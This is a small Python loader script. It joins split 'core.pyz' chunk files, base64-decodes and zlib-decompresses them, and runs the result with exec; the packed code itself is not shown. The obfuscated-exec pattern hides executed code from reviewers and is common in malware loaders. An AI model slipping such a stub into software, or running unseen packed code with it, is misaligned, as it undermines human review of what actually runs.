import base64
import glob
import os
import re
import zlib


def _key(path):
    m = re.search(r"(\d+)$", path)
    return int(m.group(1)) if m else -1


payload = ""
for path in sorted(glob.glob("core.pyz.*"), key=_key):
    with open(path, "r", encoding="ascii") as f:
        payload += f.read()

if not payload and os.path.exists("core.pyz"):
    with open("core.pyz", "r", encoding="ascii") as f:
        payload = f.read()

source = zlib.decompress(base64.b64decode(payload))
exec(compile(source, "core.py", "exec"))
